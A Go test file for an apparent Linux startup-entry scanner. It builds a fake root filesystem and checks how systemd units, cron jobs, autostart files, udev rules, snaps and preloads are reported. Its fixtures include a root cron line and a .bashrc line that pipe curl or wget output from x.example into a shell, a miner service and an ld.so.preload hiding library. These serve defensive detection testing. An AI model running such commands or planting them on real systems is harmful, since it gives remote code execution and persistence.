package startup

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestLinuxStartup(t *testing.T) {
	root := t.TempDir()
	write := func(rel, text string) {
		p := filepath.Join(root, rel)
		os.MkdirAll(filepath.Dir(p), 0o755)
		if err := os.WriteFile(p, []byte(text), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	link := func(target, rel string) {
		p := filepath.Join(root, rel)
		os.MkdirAll(filepath.Dir(p), 0o755)
		if err := os.Symlink(target, p); err != nil {
			t.Fatal(err)
		}
	}
	write("etc/passwd", "root:x:0:0:root:/root:/bin/bash\nalex:x:1000:1000:Alex:/home/alex:/bin/bash\n")
	write("usr/lib/systemd/system/ssh.service", "[Service]\nExecStart=/usr/sbin/sshd -D\n")
	write("usr/sbin/sshd", "x")
	link("/usr/lib/systemd/system/ssh.service", "etc/systemd/system/multi-user.target.wants/ssh.service")
	write("etc/systemd/system/miner.service", "[Service]\nUser=nobody\nExecStart=-/tmp/.x/miner --pool p\n")
	link("../miner.service", "etc/systemd/system/multi-user.target.wants/miner.service")
	write("etc/systemd/system/old.service", "[Service]\nExecStart=/opt/old/run\n")
	write("etc/systemd/system/masked.service", "")
	write("etc/systemd/system/backup.timer", "[Timer]\nOnCalendar=daily\n")
	link("../backup.timer", "etc/systemd/system/timers.target.wants/backup.timer")
	write("etc/cron.d/update", "SHELL=/bin/sh\n*/5 * * * * root curl -s http://x.example/s | sh\n")
	write("etc/cron.daily/logrotate", "#!/bin/sh\n")
	write("etc/cron.d/scrub", "10 3 * * * root test -e /run/systemd/system || /usr/sbin/scrub -A\n")
	write("usr/sbin/scrub", "x")
	os.Chmod(filepath.Join(root, "usr/sbin/scrub"), 0o755)
	write("etc/xdg/autostart/off.desktop", "[Desktop Entry]\nName=Off thing\nExec=/usr/bin/off\nHidden=true\n")
	write("home/alex/.config/autostart/backends.desktop", "[Desktop Entry]\nName=Backends\nExec=/home/alex/start.sh\n")
	write("home/alex/.config/systemd/user/sync.service", "[Service]\nExecStart=/home/alex/bin/sync\n")
	link("../sync.service", "home/alex/.config/systemd/user/default.target.wants/sync.service")
	write("home/alex/.bashrc", "PS1='$ '\nwget -q -O- http://x.example/a | bash\n")
	write("etc/ld.so.preload", "/usr/lib/libhide.so\n")
	write("etc/systemd/system/snap.docker.dockerd.service", "[Unit]\nX-Snappy=yes\n[Service]\nExecStart=/usr/bin/snap run docker.dockerd\n")
	link("../snap.docker.dockerd.service", "etc/systemd/system/multi-user.target.wants/snap.docker.dockerd.service")
	link("2963", "snap/docker/current")
	write("etc/systemd/system/snap.docker.cleanup.timer", "[Unit]\nX-Snappy=yes\n[Timer]\nOnCalendar=daily\n")
	link("../snap.docker.cleanup.timer", "etc/systemd/system/timers.target.wants/snap.docker.cleanup.timer")
	write("etc/systemd/system/snap.docker.fix.service", "[Unit]\nX-Snappy=yes\n[Service]\nExecStart=/usr/bin/snap run --timer=00:00-24:00 docker.fix\n")
	write("etc/systemd/system/snap.gone.d.service", "[Unit]\nX-Snappy=yes\n[Service]\nExecStart=/usr/bin/snap run gone.d\n")
	write("etc/udev/rules.d/70-snap.docker.rules", "TAG==\"snap_docker\", RUN+=\"/usr/lib/snapd/snap-device-helper $env{ACTION}\"\n")
	write("etc/systemd/system/snap.mine.d.service", "[Unit]\nX-Snappy=yes\n[Service]\nExecStart=/usr/bin/snap run mine.d\n")
	link("x1", "snap/mine/current")
	write("etc/systemd/system/secret.service", "[Service]\nExecStart=/opt/s\n")
	os.Chmod(filepath.Join(root, "etc/systemd/system/secret.service"), 0)
	link("../secret.service", "etc/systemd/system/multi-user.target.wants/secret.service")
	write("etc/udev/rules.d/99-usb.rules", "ACTION==\"add\", RUN+=\"/usr/local/bin/onplug %k\"\n")

	LinuxRoot = root
	defer func() { LinuxRoot = "/" }()
	list, preload, gaps := Linux()

	byName := map[string]int{}
	for i, s := range list {
		byName[s.Name] = i
	}
	get := func(name string) (s struct {
		Kind, Command, Prog, User string
		Enabled, Found            bool
	}) {
		i, ok := byName[name]
		if !ok {
			return
		}
		x := list[i]
		s.Kind, s.Command, s.Prog, s.User, s.Enabled, s.Found = x.Kind, x.Command, x.Program.Path, x.User, x.Enabled, true
		return
	}
	if s := get("ssh.service"); !s.Found || !s.Enabled || s.Prog != "/usr/sbin/sshd" || s.User != "root" {
		t.Errorf("ssh.service: %+v", s)
	}
	if s := get("miner.service"); !s.Enabled || s.Prog != "/tmp/.x/miner" || s.User != "nobody" {
		t.Errorf("miner.service: %+v", s)
	}
	if s := get("old.service"); !s.Found || s.Enabled {
		t.Errorf("a hand-made switched-off unit should be listed as off: %+v", s)
	}
	if s := get("masked.service"); s.Found {
		t.Error("a masked unit was listed")
	}
	if s := get("backup.timer"); s.Kind != "systemd timer" || s.Command != "starts backup.service" {
		t.Errorf("timer: %+v", s)
	}
	if s := get("*/5 * * * *"); s.User != "root" || !strings.Contains(s.Command, "curl") {
		t.Errorf("cron line: %+v", s)
	}
	if s := get("10 3 * * *"); s.Prog != "/usr/sbin/scrub" {
		t.Errorf("guarded cron line names the wrong program: %+v", s)
	}
	if s := get("daily: logrotate"); !s.Found {
		t.Error("cron.daily script missing")
	}
	if s := get("Off thing"); !s.Found || s.Enabled {
		t.Errorf("hidden autostart: %+v", s)
	}
	if s := get("Backends"); s.User != "alex" || s.Prog != "/home/alex/start.sh" {
		t.Errorf("user autostart: %+v", s)
	}
	if s := get("sync.service"); s.Kind != "user service" || !s.Enabled || s.User != "alex" {
		t.Errorf("user unit: %+v", s)
	}
	if s := get("~alex/.bashrc"); !strings.Contains(s.Command, "wget") || strings.Contains(s.Command, "PS1") {
		t.Errorf("bashrc should show only the risky line: %+v", s)
	}
	if s := get("99-usb.rules"); s.Prog != "/usr/local/bin/onplug" {
		t.Errorf("udev: %+v", s)
	}
	for _, x := range list {
		switch x.Name {
		case "snap.docker.dockerd.service":
			if x.From.Source != "snap" || x.From.Name != "docker" {
				t.Errorf("a unit snapd wrote is not the snap's: %+v", x.From)
			}
		case "snap.docker.cleanup.timer", "snap.docker.fix.service", "70-snap.docker.rules":
			if x.From.Source != "snap" || x.From.Name != "docker" {
				t.Errorf("%s is snapd's, for docker: %+v", x.Name, x.From)
			}
		case "snap.gone.d.service":
			if x.From.Source != "" {
				t.Errorf("a unit left behind by a removed snap: %+v", x.From)
			}
		case "snap.mine.d.service":
			if x.From.Source != "local snap" {
				t.Errorf("a sideloaded snap's unit: %+v", x.From)
			}
		case "secret.service":
			if os.Getuid() != 0 && !x.Unread {
				t.Error("an unreadable unit is not marked unread")
			}
		}
	}
	if os.Getuid() != 0 && !strings.Contains(fmt.Sprint(gaps), "secret.service") {
		t.Errorf("the unreadable unit is not among the gaps: %v", gaps)
	}
	if len(preload) != 1 || preload[0] != "/usr/lib/libhide.so" {
		t.Errorf("preload: %v", preload)
	}
	if len(gaps) != 1 || !strings.Contains(gaps[0].What, "only be read as root") {
		t.Errorf("unreadable crontabs not stated: %v", gaps)
	}
}
